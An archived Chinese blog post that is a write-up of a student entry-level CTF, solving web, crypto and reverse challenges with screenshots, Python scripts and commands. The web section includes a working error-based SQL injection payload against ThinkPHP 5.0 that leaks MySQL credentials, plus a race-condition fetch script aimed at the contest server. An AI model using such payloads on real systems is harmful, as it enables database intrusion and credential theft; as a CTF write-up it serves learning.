---
title: 豌豆杯入学CTF
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/wandouctf
published_at: '2019-10-16'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- ctf
- 豌豆
summary: 1.题目:小可爱 第一步肯定是绕过本地回环地址 一开始想到的是x-forward-for等告诉服务器我的地址但发现没有绕过 看题目题目是说来源地址想到了referer成功绕过 这里没啥思路只能爆破 密码为orange 访问到另外一个页面
  然后登录。 发现是一张迪丽热巴的图片 这个主管很喜欢迪丽热巴啊！！ 将图片下载下来...
license: 版权归原作者所有
content_hash: sha256:4f254d84b74b8484d017e03d6e70c4189b1f5121a4291fc8a0d0d8925f68000c
---

> **原文标题**：豌豆杯入学CTF
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/wandouctf>
> **发布日期**：2019-10-16 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

1.题目:小可爱
第一步肯定是绕过本地回环地址

![CC25B038-F2D2-4F85-93F7-F51924B8DAB8.png](./images/01.webp)

一开始想到的是`x-forward-for`等告诉服务器我的地址但发现没有绕过 看题目题目是说来源地址想到了`referer`成功绕过

![BC410D27-3BE1-40E5-ABF5-777F7144F502.png](./images/02.webp)

![AEA1A04B-27BA-4393-953B-75D948C95027.png](./images/03.webp)

这里没啥思路只能爆破

![B9E617B3-EF26-477B-B78C-534C490FB3C4.png](./images/04.webp)

密码为orange 访问到另外一个页面 然后登录。 发现是一张迪丽热巴的图片 这个主管很喜欢迪丽热巴啊！！

![122FC809-D249-4228-9EB5-1E7F101BB7C1.png](./images/05.webp)

![ADBC80E5-9B6D-4483-B1D4-286FE4B9E3F2.png](./images/06.webp)

将图片下载下来，用`binwalk`查看下发现有压缩包!`foremost`下得到压缩包发现有密码

![70BBCD6F-2D2E-4D93-8F11-80D576A5CB54.png](./images/07.webp)

![DABA844F-3716-4889-96CA-04A7E6137C96.png](./images/08.webp)

这个地方解了很久发现使用Dilraba的md5。。。。

![F0312D7E-FC35-4DE9-86AF-D5A0F5796C97.png](./images/09.webp)

得到一张图片再一次foremost得到一个压缩包成功拿到flag

![C065BA1C-B8B1-4157-9E8A-D6BD23ED6440.png](./images/10.webp)

2.题目:单身二十年

![EA018BA0-F2BB-4204-9784-8E3585F3511B.png](./images/11.webp)

```
<?php

header("Content-type:text/html;charset=utf-8");
show_source(__FILE__);
if($_COOKIE['token']=='5D41402ABC4B2A76B9719D911017C592'){
    $file    =    'dump/'.md5(base64_encode(mt_rand(1,100))).'.txt';
    file_put_contents($file,file_get_contents('327A6C4304AD5938EAF0EFB6CC3E53DC.php'));
    sleep(10);
    unlink($file);
}else{
    header('Location: index.php');
}

setcookie("token");

?>
```

看懂源码发现访问页面会睡眠十秒他会把flag写入到一个1到100随机数字经过base64,md5的txt文件里。
一种是用burp直接get到这里我就不演示了,我是直接写的python,访问下页面执行脚本就行了。

![9BB9177B-2227-4784-A0BB-B029ED948AF3.png](./images/12.webp)

```
import base64
import hashlib
import requests
for i in range(1,101):
	headers = {'Content-type':'text/html;charset=utf-8'}
	encodestr = base64.b64encode(str(i).encode('utf-8'))
	cookies = {'token':'5D41402ABC4B2A76B9719D911017C592'}
	#print(encodestr)
	m = hashlib.md5()
	m.update(encodestr)
	#print(m.hexdigest())
	a = m.hexdigest()
	url = 'http://106.14.145.133:8081/web10/dump/'+a+'.txt'
	#print(url)
	url_get = requests.get(url,headers=headers,cookies=cookies,timeout=2)
	#print(url_get.headers)
	#print(url_get.cookies)
	if url_get.status_code == 200:
		print(url_get.text)
```

3.题目:初心不改

![1975DE5B-D07B-4569-B8D0-E7171F2A034C.png](./images/13.webp)

访问页面发现是一个thinkphp5.0 一猜就是sql注入
一开始以为是构造一个注入然后load_file到flag后来发现想多了，直接通过payload拿到mysql账号密码
`/index.php?ids[0,updatexml(0,concat(0xa,user()),0)]=1`

![BA7D4195-9527-4B06-A1D8-28ABF453FE46.png](./images/14.webp)

主页查看源码发现有一个phpmyadmin，登陆后成功拿到flag

![73F165EC-C956-40AD-9106-ADE323691340.png](./images/15.webp)

## web题我是全部AK掉了有些题目是通过exp直接拿到flag太简单了就不讲了。 ![ADE2EF99-DEF7-46F4-AA7D-066EC4402E12.png](./images/16.webp) Crypto题

1.题目:震惊，凯撒竟被4人关在一密室

```
凯撒被4个人关在一个密室里！
aCU3QjkxMjkxMTA3bjVnMTZoNjNjJTdEY2cwNDBoM2g4aTRlMDc3ZmYz
```

先是base64

![9B275494-53D5-4527-8A72-F5844E6A5CD8.png](./images/17.webp)

然后url编码

![647F179F-6624-426A-924B-3538D10E806A.png](./images/18.webp)

栅栏编码四组

![9D959343-EA85-4A6D-85A4-7D017E27DDE7.png](./images/19.webp)

凯撒拿到flag

![9192AE6D-3539-4AC4-83FD-97E3D50A533A.png](./images/20.webp)

2.题目:粗心大意的主管
已知密文为:925♥♥♥A2D74♥♥DDE4♥EBC0♥♥♥1D0E♥♥7
原文为:8E5♥♥C14DCD♥CDE8♥♥55F3738♥11DE7A。
写个python就行了

```
# -*- coding: utf-8 -*-
import string
import hashlib
payloads = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ'

for a in payloads:
    for b in payloads:
        for c in payloads:
        	for d in payloads:
        		for e in payloads:
        			for f in payloads:
			            s = "8E5"+a+d+"C14DCD"+b+"CDE8"+e+c+"55F3738"+f+"11DE7A"
			            tmp = hashlib.md5(s).hexdigest().upper()
			            if '925' in tmp and 'A2D74' in tmp and 'DDE4' in tmp and 'EBC0' in tmp:
			                print(s)
		               		print(tmp)
```

3.题目:畸形的凯撒
密文：afZ_rCI[kA55#;ASc9*%$c

```
char="afZ_rCI[kA55#;ASc9*%$c"
i = 0
flag = ""
while i < len(char):
	num = ord(char[i])+(i+5)
	flag+=chr(num)
	i+=1
print(flag)
```

## REVERSE[⌗](#reverse)

1.题目:机密文件
用NET.Reflector Pro工具打开文件

![6B517F8B-57C6-43CC-AD32-AF739244D967.png](./images/21.webp)

看到源代码
发现是aes加密使用openssl解密或者用c#再写一个解密的
password也在里面

![27E2F10D-6444-4F29-A275-9BBA743B8386.png](./images/22.webp)

![593D7C75-0E7F-4421-A4C7-A572F8ED6572.png](./images/23.webp)

```
openssl aes-128-cbc -nosalt -d -in secret.636748579460890458.bin -iv 6b6a704853325367344c716637754e65 -K 6b6a704853325367344c716637754e65 -p
```
